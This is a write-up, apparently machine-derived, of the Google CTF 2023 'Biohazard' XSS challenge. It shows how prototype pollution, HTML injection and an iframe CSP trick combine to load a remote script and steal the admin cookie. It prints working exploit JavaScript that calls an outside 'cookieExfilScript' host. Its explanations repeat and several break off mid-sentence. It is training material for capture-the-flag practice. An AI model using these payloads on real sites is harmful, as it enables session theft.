# Biohazard

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E4DBFB95F74C682A`
> Repository: google/google-ctf
> Original path: 2023/quals/web-biohazard/README.md
> Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2023/quals/web-biohazard/README.md
> License: Apache-2.0
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** 2023
**Difficulty:** 

## Description

Given Strict CSP and Trusted Types enforcement, I wanted to make a challenge which is still vulnerable to XSS. To mimic commonly used setup at Google, I've used Closure Library and safevalues which are both open sourced. I've introduced a few vulnerabilities such as Prototype Pollution and HTML injection. And I've also exposed several exploitation/bypass primitives such as DOM clobbering (through HTML injection) and use of template. The hope was to maximize the potential of unintended solutions, so that all of us can learn something out of this challenge.

## Concept

Given Strict CSP and Trusted Types enforcement, I wanted to make a challenge which is still vulnerable to XSS. To mimic commonly used setup at Google, I've used Closure Library and safevalues which are both open sourced. I've introduced a few vulnerabilities such as Prototype Pollution and HTML injection. And I've also exposed several exploitation/bypass primitives such as DOM clobbering (through HTML injection) and use of template. The hope was to maximize the potential of unintended solutions, so that all of us can learn something out of this challenge.

## Objective

Find XSS in the Bio+ site, and use it to steal the admin cookie (i.e. flag).

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Prototype Pollution
- Prototype Pollution (command 2)
- Prototype Pollution (command 3)
- Reviving XSS Auditor primitive

## Phases

### analysis: Prototype Pollution

Object.assign is usually not vulnerable to Prototype Pollution, such as the following. However, it is vulnerable when Object.prototype is passed in the first argument. And main.js has the same vulnerability. Therefore, if you send a JSON request which contains proto key to the /create endpoint, you can cause Prototype Pollution in the bio page.

```js
Object.assign({}, JSON.parse('{"__proto__":{"polluted": true}}'));
console.log(Object.prototype.polluted); // undefined
```

### analysis: Prototype Pollution (command 2)

Object.assign is usually not vulnerable to Prototype Pollution, such as the following. However, it is vulnerable when Object.prototype is passed in the first argument. And main.js has the same vulnerability. Therefore, if you send a JSON request which contains proto key to the /create endpoint, you can cause Prototype Pollution in the bio page.

```js
Object.assign(({})['__proto__'], JSON.parse('{"polluted": true}'));
console.log(Object.prototype.polluted); // true
```

### analysis: Prototype Pollution (command 3)

Object.assign is usually not vulnerable to Prototype Pollution, such as the following. However, it is vulnerable when Object.prototype is passed in the first argument. And main.js has the same vulnerability. Therefore, if you send a JSON request which contains proto key to the /create endpoint, you can cause Prototype Pollution in the bio page.

```js
interestObj = {"favorites":{}};
const uuid = viewPath[1];
const xhr = new XMLHttpRequest();
xhr.addEventListener("load", () => {
  if (xhr.status === 200) {
    const json = JSON.parse(xhr.response);
    for (const key of Object.keys(json)) {
      if (interestObj[key] === undefined) {
        interestObj[key] = json[key];
      } else{
        Object.assign(interestObj[key], json[key]);
      }
    }
  } else {
    alert(xhr.response);
    location.href = '/';
  }
});
xhr.open('GET', `/bio/${uuid}`, false);
xhr.send();
```

### analysis: Reviving XSS Auditor primitive

Now that we have Prototype Pollution and HTML injection (with arbitrary attribute control) in hand, what should we do? In bootstrap.js, the editor variable looks suspicious. This editor variable is used in main.js to include an additional script. If we can overwrite the editor variable, we can trigger an XSS! If you take a look at the Closure sanitizer config, you will notice that is specifically allowed. You can use the csp attribute in iframe to block certain resources inside iframe (using CSP

```js
if (!location.pathname.startsWith('/view/')) {
  ...
  editor = (x=>x)`/static/editor.js`;
}
```

### analysis: Reviving XSS Auditor primitive (command 2)

Now that we have Prototype Pollution and HTML injection (with arbitrary attribute control) in hand, what should we do? In bootstrap.js, the editor variable looks suspicious. This editor variable is used in main.js to include an additional script. If we can overwrite the editor variable, we can trigger an XSS! If you take a look at the Closure sanitizer config, you will notice that is specifically allowed. You can use the csp attribute in iframe to block certain resources inside iframe (using CSP

```js
import {trustedResourceUrl} from 'safevalues';
import {safeScriptEl} from 'safevalues/dom';

...
function loadEditorResources() {
  ...
  const script = document.createElement('script');
  safeScriptEl.setSrc(script, trustedResourceUrl(editor));
  document.body.appendChild(script);
}

window.addEventListener('DOMContentLoaded', () => {
  render();
  if (!location.pathname.startsWith('/view/')) {
    loadEditorResources();
  }
});
```

### analysis: Reviving XSS Auditor primitive (command 3)

Now that we have Prototype Pollution and HTML injection (with arbitrary attribute control) in hand, what should we do? In bootstrap.js, the editor variable looks suspicious. This editor variable is used in main.js to include an additional script. If we can overwrite the editor variable, we can trigger an XSS! If you take a look at the Closure sanitizer config, you will notice that is specifically allowed. You can use the csp attribute in iframe to block certain resources inside iframe (using CSP

```js
var Const = goog.string.Const;
var unsafe = goog.html.sanitizer.unsafe;
var builder = new goog.html.sanitizer.HtmlSanitizer.Builder();
builder = unsafe.alsoAllowTags(
    Const.from('IFRAME is required for Youtube embed'), builder, ['IFRAME']);
sanitizer = unsafe.alsoAllowAttributes(
    Const.from('iframe#src is required for Youtube embed'), builder,
    [
      {
      tagName: 'iframe',
      attributeName: 'src',
      policy: (s) => s.startsWith('https://') ? s : '',
      }
    ]).build();
```

### analysis: Defining `editor`

Since the editor variable is undefined inside the iframe, we just need to define it. There are 2 ways of doing this. 1. Use HTML injection to define editor using DOM clobbering. 2. Use Prototype Pollution to define editor. Note that since the editor script will be only loaded outside of /view/ path, the iframe has to point to something else, such as /views/view/. This is possible because the challenge is an SPA and always configured to load the main page no matter what the URL is. Here are the P

```js
// https://biohazard-web.2023.ctfcompetition.com
const challengeOrigin = window.origin;
const cookieExfilScript = 'https://attack.shhnjk.com/alert.js';

const firstResponse = await fetch('/create', {
  method:'POST',
  headers: {
    "Content-Type": "application/json",
  },
  body: `{"name":"test","introduction":"","favorites":{"hobbies":"","sports":""}, "__proto__": {"* ID": true}}`
});
const firstBio = await firstResponse.json();

const secondResponse = await fetch('/create', {
  method:'POST',
  headers: {
    "Content-Type": "application/json",
  },
  body: `{"name":"test","introduction":"","favorites":{"hobbies":"","sports":""}, "__proto__": {"* CSP": true}}`
});
const secondBio = await secondResponse.json();

location.href = `/view/${secondBio.id}`;
```

### analysis: Defining `editor` (command 2)

Since the editor variable is undefined inside the iframe, we just need to define it. There are 2 ways of doing this. 1. Use HTML injection to define editor using DOM clobbering. 2. Use Prototype Pollution to define editor. Note that since the editor script will be only loaded outside of /view/ path, the iframe has to point to something else, such as /views/view/. This is possible because the challenge is an SPA and always configured to load the main page no matter what the URL is. Here are the P

```js
// https://biohazard-web.2023.ctfcompetition.com
const challengeOrigin = window.origin;
const cookieExfilScript = 'https://attack.shhnjk.com/alert.js';

const firstResponse = await fetch('/create', {
  method:'POST',
  headers: {
    "Content-Type": "application/json",
  },
  body: `{"name":"test","introduction":"","favorites":{"hobbies":"","sports":""}, "__proto__": {"editor": ["${cookieExfilScript}"]}}`
});
const firstBio = await firstResponse.json();

const secondResponse = await fetch('/create', {
  method:'POST',
  headers: {
    "Content-Type": "application/json",
  },
  body: `{"name":"test","introduction":"","favorites":{"hobbies":"","sports":""}, "__proto__": {"* CSP": true}}`
});
const secondBio = await secondResponse.json();

location.href=`/view/${secondBio.id}`;
```

## Source

- Repository: `google/google-ctf`
- Path: `2023/quals/web-biohazard/README.md`
- Commit: `3aae686bc6fc976304c7d50b9c3b6b6ada3613a7`
- URL: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2023/quals/web-biohazard/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
